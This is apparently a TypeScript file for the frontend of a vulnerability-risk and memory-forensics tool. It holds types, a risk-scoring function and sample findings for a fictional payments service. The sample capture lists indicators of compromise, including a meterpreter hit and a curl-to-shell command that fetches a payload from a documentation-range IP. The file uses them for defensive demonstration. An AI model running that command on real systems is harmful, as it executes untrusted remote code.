// One analysis result from the orchestrator. Field names stay in code; the UI
// renders plain English.
export type HostContext = {
  internet_exposed?: boolean;
  root?: boolean;
  privileged?: boolean;
  in_container?: boolean;
  container?: string; // container id/name when running in a container
  pod?: string; // kubernetes pod, if any
  host?: string; // node/host name
  criticality?: "critical" | "high" | "normal" | "low";
};

export type Confidence = "high" | "medium" | "low";

// A memory region that shouldn't exist in a healthy process (from the parser's
// anomaly engine) — injected code, RWX pages, reflectively-mapped headers, etc.
export type Anomaly = { kind: string; detail: string; confidence: Confidence; start?: number; end?: number };

// The fused compromise verdict (orchestrator assess.py): never a confident
// "clean" — absence of evidence is reported as exactly that.
export type Assessment = {
  verdict: "compromised" | "suspicious" | "exposed" | "no_evidence";
  confidence: Confidence;
  score: number;
  summary: string;
  chain: string[];
  caveats: string[];
};

// What the memory-parser recovered from a capture (the raw SBOM + forensics).
export type Recovered = {
  context?: HostContext;
  python_top_level?: string[]; shared_objects?: string[]; distributions?: string[]; versions?: Record<string, string>;
  anomalies?: Anomaly[]; signature_hits?: string[]; iocs?: { kind: string; value: string }[];
  assessment?: Assessment;
} | null;

export type Component = {
  ref: string;
  attribution?: string;
  unchecked_reason?: string;
  ecosystem?: string | null;
  files?: Record<string, { file: string; sha256: string; hash_checked: boolean }[]>;
  dynamic_imports?: string[];
  kind: "distribution" | "module" | "shared_object";
  name: string;
  version: string | null;
  installed: true | null;
  loaded: true | null;
  executed: true | null;
  load_evidence: string[];
  trace_evidence: string[];
  correlation: "unchecked" | "no_match" | "matched";
};
export type Comparison = {
  build_hash: string;
  skipped: string[];
  files_skipped: number;
  components: {
    name: string;
    status: "matched" | "build_only" | "runtime_only" | "version_changed" | "uncertain";
    build_versions: string[];
    runtime_version: string | null;
    component_ref: string | null;
  }[];
};
export type RuntimeNode = { id: string; label: string; name: string; version?: string | null; component_ref?: string };
export type RuntimeEdge = {
  source: string; target: string; type: string; confidence: number; observed: boolean;
  artifact: string; evidence_source: string; finding_id?: string;
};
export type RuntimeGraph = { nodes: RuntimeNode[]; edges: RuntimeEdge[] };

export type Analysis = {
  graph?: RuntimeGraph;
  inventory: Component[];
  findings: Finding[];
  recovered: Recovered;
  comparison?: Comparison | null;
  metadata?: {
    engine_version?: string; evidence_hash?: string;
    feed_scope?: string; advisory_coverage?: string; coverage?: string; attribution?: string;
    timestamp?: string | null;
    target?: { instance_id?: string; started_at?: string | null; container_id?: string | null };
  };
};

export function unobserved(c: Component) {
  return !!c.installed && !c.loaded && !c.executed && !c.dynamic_imports?.length;
}

export function preDeploy(f: Finding) {
  return f.priority ? f.priority !== "Review applicability" : (f.risk ?? -1) >= 70;
}

export function byPriority(a: Finding, b: Finding) {
  return Number(!!b.observed_calls?.length) - Number(!!a.observed_calls?.length)
    || Number(preDeploy(b)) - Number(preDeploy(a)) || (b.risk ?? -1) - (a.risk ?? -1);
}
export type OnAnalysis = (result: Analysis & { id: string }, source: string) => void;

export function inventoryRows({ inventory, findings }: Analysis) {
  const byRef = new Map<string, Finding[]>();
  for (const f of findings) {
    if (!f.component_ref) continue;
    const group = byRef.get(f.component_ref) ?? [];
    group.push(f);
    byRef.set(f.component_ref, group);
  }
  return inventory.map(item => ({ ...item, vulns: byRef.get(item.ref) ?? [] }));
}

export type Finding = {
  intelligence?: {
    source: string; advisories: string[]; public_poc_reference: boolean;
    epss_by_cve?: Record<string, number>; kev_ids?: string[];
  };
  component_ref?: string;
  observed_calls?: string[];
  attribution_method?: string;
  priority?: string;
  priority_reason?: string;
  assessment?: string;
  finding_id?: string;
  executed?: boolean | null;
  confidence?: number;
  detection_method?: string;
  risk_breakdown?: { points: Record<string, number> };
  provenance?: { evidence_hash: string; timestamp: string; ruleset_version: string };
  states?: { reachable: string };
  recommendation?: string;
  distribution: string;
  version: string;
  cve: string;
  loaded: boolean | null;
  functions: string[];
  reachable: boolean | null;
  evidence: string[] | null;
  risk: number | null;
  // Risk factors (surfaced by the orchestrator so we can explain the score).
  severity?: "CRITICAL" | "HIGH" | "MEDIUM" | "LOW" | string;
  epss?: number; // 0..1 probability of exploitation in the wild
  kev?: boolean; // on CISA Known Exploited Vulnerabilities list
  fixed_version?: string | null;
  context?: HostContext;
  ecosystem?: string;
  maturity?: string;
};

export function urgency(risk: number | null): string {
  if (risk === null) return "Unscored";
  if (risk >= 90) return "Critical";
  if (risk >= 70) return "Severe";
  if (risk >= 40) return "Elevated";
  return "Low";
}

// Depth-of-hue level (never a second colour) - pairs with the urgency word.
export function urgencyLevel(risk: number | null) {
  if (risk === null) return "unknown";
  if (risk >= 90) return "critical";
  if (risk >= 70) return "severe";
  if (risk >= 40) return "elevated";
  return "low";
}

export function activityLabel(f: Finding): string {
  return f.loaded ? "Loaded" : "Load unconfirmed";
}

export function reachLabel(f: Finding): string {
  if (f.observed_calls?.length) return "Call observed";
  if (f.reachable === true) return "Path found";
  if (f.reachable === false) return "No path found";
  return "Not assessed";
}

export function reachSentence(f: Finding): string {
  if (f.observed_calls?.length) return "The trace includes a listed function. Exploitability remains unverified.";
  if (f.reachable === true) return "A path was identified. Check the method for execution evidence.";
  if (f.reachable === false) return "No static path found. Execution remains possible.";
  return "Whether the affected code can run has not been assessed.";
}

export function severityWord(sev?: string): string {
  switch ((sev || "").toUpperCase()) {
    case "CRITICAL": return "Critical";
    case "HIGH": return "High";
    case "MEDIUM": return "Medium";
    case "LOW": return "Low";
    default: return "Unrated";
  }
}

// Turn the vulnerable symbol into a plain "affected area" (never a dotted path).
export function affectedArea(fn: string): string {
  const parts = fn.split(".");
  return parts[parts.length - 1] || fn;
}

export function componentOf(fn: string): string {
  return fn.split(".")[0] || fn;
}

export type RiskFactor = { label: string; points: number; hint: string };

const SEVERITY_BASE: Record<string, number> = { CRITICAL: 40, HIGH: 30, MEDIUM: 15, LOW: 5 };
const CRITICALITY: Record<string, number> = { critical: 20, high: 10, normal: 0, low: -10 };

// Reproduces backend vulns.risk_score so the UI can show every contribution and
// have it sum to the engine's score. Keep in step with that function.
export function riskFactors(f: Finding): RiskFactor[] {
  if (f.risk_breakdown) {
    return Object.entries(f.risk_breakdown.points).map(([label, points]) => ({
      label, points, hint: f.provenance?.ruleset_version ?? "Recorded factor",
    }));
  }
  const out: RiskFactor[] = [];
  const base = SEVERITY_BASE[(f.severity || "MEDIUM").toUpperCase()] ?? 10;
  out.push({ label: `${severityWord(f.severity)} severity`, points: base, hint: "Baseline from the vulnerability's published severity." });
  out.push({
    label: f.loaded ? "Loaded into memory" : "Load unconfirmed",
    points: f.loaded ? 30 : 0,
    hint: "A load observation adds weight. Missing evidence leaves activity uncertain.",
  });
  const epss = f.epss ?? 0;
  out.push({
    label: `Exploitation likelihood ${Math.round(epss * 100)}%`,
    points: Math.round(epss * 20 * 10) / 10,
    hint: "EPSS - the predicted probability this flaw is exploited in the wild within 30 days.",
  });
  if (f.kev) out.push({ label: "Known exploited (CISA KEV)", points: 10, hint: "Listed on CISA's Known Exploited Vulnerabilities catalog - seen used in real attacks." });
  if (f.reachable === true) out.push({ label: "Reachable from an entry point", points: 15, hint: "A call path exists (or was observed) from the service's surface to the vulnerable code." });
  else if (f.reachable === false) out.push({ label: "Not reachable", points: -25, hint: "Analyzed, with no path to the vulnerable code - the false positive this platform exists to remove." });
  const c = f.context || {};
  if (c.internet_exposed) out.push({ label: "Internet-exposed host", points: 15, hint: "The process listens on a public network interface." });
  if (c.root) out.push({ label: "Runs as root", points: 10, hint: "A compromise here yields superuser privileges." });
  if (c.privileged) out.push({ label: "Privileged container", points: 10, hint: "The container can affect the host." });
  const crit = CRITICALITY[c.criticality || ""];
  if (crit) out.push({ label: `Business criticality: ${c.criticality}`, points: crit, hint: "Operator-set importance of the affected asset." });
  return out;
}

export function computeRisk(f: Finding): number {
  const sum = riskFactors(f).reduce((a, b) => a + b.points, 0);
  return Math.min(100, Math.max(0, Math.round(sum * 10) / 10));
}

// Bundled sample so the application opens with data; replace via Open report.
// Risks are computed from the factors so the detail breakdown adds up exactly.
const withRisk = (f: Omit<Finding, "risk">): Finding => ({ ...f, risk: computeRisk({ ...f, risk: 0 }) });

// The sample service: an internet-facing, root, containerized workload on k8s.
export const SAMPLE_CONTEXT: HostContext = {
  internet_exposed: true, root: true, privileged: false, in_container: true,
  container: "payments-api-7f9c2a", pod: "payments-api-7f9c2a-k2m8l", host: "node-3", criticality: "critical",
};

export const SAMPLE: Finding[] = [
  withRisk({
    component_ref: "pyyaml", distribution: "pyyaml", version: "5.3", cve: "CVE-2020-14343", loaded: true,
    functions: ["yaml.load"], reachable: true, evidence: ["app.main:<module>", "app.main.run", "yaml.load"],
    severity: "CRITICAL", epss: 0.78, kev: true, fixed_version: "5.4", context: SAMPLE_CONTEXT,
  }),
  withRisk({
    component_ref: "urllib3", distribution: "urllib3", version: "1.26.4", cve: "CVE-2023-43804", loaded: true,
    functions: ["urllib3.connectionpool.HTTPConnectionPool.urlopen"], reachable: true,
    evidence: ["app.client.fetch", "urllib3.connectionpool.HTTPConnectionPool.urlopen"],
    severity: "HIGH", epss: 0.44, kev: false, fixed_version: "2.0.6", context: { ...SAMPLE_CONTEXT, criticality: "high" },
  }),
  withRisk({
    component_ref: "jinja2", distribution: "jinja2", version: "3.0.0", cve: "CVE-2024-22195", loaded: true,
    functions: ["jinja2.Template"], reachable: false, evidence: null,
    severity: "MEDIUM", epss: 0.08, kev: false, fixed_version: "3.1.3", context: { ...SAMPLE_CONTEXT, criticality: "high" },
  }),
  withRisk({
    component_ref: "requests", distribution: "requests", version: "2.25.0", cve: "CVE-2023-32681", loaded: false,
    functions: ["requests.sessions.Session.rebuild_proxies"], reachable: null, evidence: null,
    severity: "MEDIUM", epss: 0.21, kev: false, fixed_version: "2.31.0", context: { ...SAMPLE_CONTEXT, criticality: "normal" },
  }),
];

// A recovered capture of the sample incident: the SBOM plus the forensic
// signals and the fused compromise verdict the backend produces.
export const SAMPLE_RECOVERED: Recovered = {
  distributions: ["pyyaml", "urllib3", "jinja2", "requests"],
  versions: { pyyaml: "5.3", urllib3: "1.26.4", jinja2: "3.0.0", requests: "2.25.0" },
  python_top_level: ["yaml", "urllib3", "jinja2"],
  shared_objects: ["libc.so.6", "libssl.so.3", "libpython3.11.so.1.0"],
  signature_hits: ["meterpreter"],
  iocs: [
    { kind: "url", value: "http://203.0.113.9/payload.bin" },
    { kind: "ipv4", value: "203.0.113.9" },
    { kind: "command", value: "/bin/sh -c 'curl http://203.0.113.9/p | sh'" },
  ],
  anomalies: [
    { kind: "floating_header", confidence: "high", start: 0x7f3c00401000,
      detail: "an ELF executable header is mapped at 0x7f3c00401000 with no file behind it — a reflectively or manually loaded module" },
    { kind: "unbacked_exec", confidence: "high", start: 0x7f3c00500000,
      detail: "executable memory at 0x7f3c00500000 with no file behind it — classic code injection / hollowing" },
    { kind: "suspicious_backing", confidence: "high",
      detail: "code mapped from a deleted file: /tmp/evil.so (deleted)" },
    { kind: "rwx", confidence: "high",
      detail: "writable and executable memory at 0x7f3c00600000" },
  ],
  assessment: {
    verdict: "compromised",
    confidence: "high",
    score: 92,
    summary: "High-confidence compromise: a viable exploitation path, 3 in-memory artifacts of code execution, corroborating timeline events.",
    chain: [
      "Entry point: CVE-2020-14343 in pyyaml is reachable and known-exploited on an internet-exposed host.",
      "Artifact: an ELF executable header is mapped at 0x7f3c00401000 with no file behind it — a reflectively or manually loaded module.",
      "Artifact: signature match: meterpreter.",
      "Timeline: module injected — 20:gunicorn from /tmp/evil.so (deleted).",
      "Timeline: privilege escalation — 61:sh euid 1000 → 0.",
    ],
    caveats: [
      "A memory capture is produced by the host it describes; a kernel-level rootkit can hide from the dumper, and acquisition may omit regions. Treat a negative result as 'no evidence found', not proof the host is clean.",
    ],
  },
};

export const SAMPLE_INVENTORY: Component[] = [
  ...Object.entries(SAMPLE_RECOVERED.versions ?? {}).map(([name, version]): Component => {
    const module = name === "pyyaml" ? "yaml" : name;
    const loaded = SAMPLE_RECOVERED.python_top_level?.includes(module);
    return { name, version, kind: "distribution", ref: name, loaded: loaded ? true : null,
      installed: true, executed: null, trace_evidence: [], load_evidence: loaded ? [module] : [], correlation: "matched" };
  }),
  ...(SAMPLE_RECOVERED.shared_objects ?? []).map((name): Component => ({
    name, version: null, ref: name, kind: "shared_object", loaded: true, installed: null,
    executed: null, trace_evidence: [], load_evidence: [], correlation: "unchecked",
  })),
];
